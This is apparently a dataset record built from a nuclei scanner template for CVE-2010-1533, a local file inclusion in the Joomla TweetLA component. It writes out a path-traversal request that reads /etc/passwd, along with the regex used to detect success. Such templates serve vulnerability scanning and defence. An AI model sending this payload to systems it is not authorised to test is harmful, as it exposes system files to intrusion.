# Slot: edd4dad3d9401d5f
## Domain
security/nuclei/high

## Invariant
Joomla! Component TweetLA 1.0.1 - Local File Inclusion

## Context
tags: cve2010, cve, joomla, lfi, edb, peter_hocherl, vuln
cwe: CWE-22
provenance: nuclei-templates/http/cves/2010/CVE-2010-1533.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/index.php?option=com_tweetla&controller=../../../../../../../etc/passwd%00']

## Gate
- regex part=body values=['root:.*:0:0:'] cond=or
- status part=body values=[200] cond=or

## Embedding
6vX8/yHt9wkF9RP5AgEMBf0K/PoI/xf8+/7x6wvJC/b0AggI7O/4CfoB+frs9f0FAAIK8/gB+vsUF/kJCxDMHwEN/fr1B/gGCR0JCQsC9/X4+gEI/AX7Gwn+9+gbAOf+CPz3f+sGCPkNEAXrBvwJ+fzh/ucH9v8FBAAX/wgMEAsRHfkYAQEDA+8ACP709fj2AQ/0Efv3/hrsHP/4/AD7BgbrDizu3voIEff8DAbyBgkEGwUWAAH3G/YC++j9AOf9++4S+fjpC+oqCwEV5v0I7QD4/AMIC+QL9QweDvz375sCAP/r5vMF9QcZC/Th7QEN/vgB/PHvBhIILQX68Awd/ugB8/EXCxEMDALhBvEH/g77+wT+DhXw/gD9+hAGCvQHAwX2H/rzGv39+Qzz+QAPBfgK9/QE9/UOBgX1/vIH/LMEEv/4BPzp9v39Bv32/woKCBX4/gk+Du4N8/f9BPQRFAsJ//n0BQPsFukD++T3+gL3EQwBABYLDvX39QLzBxH6

## Metadata
- source: marked
- severity: high
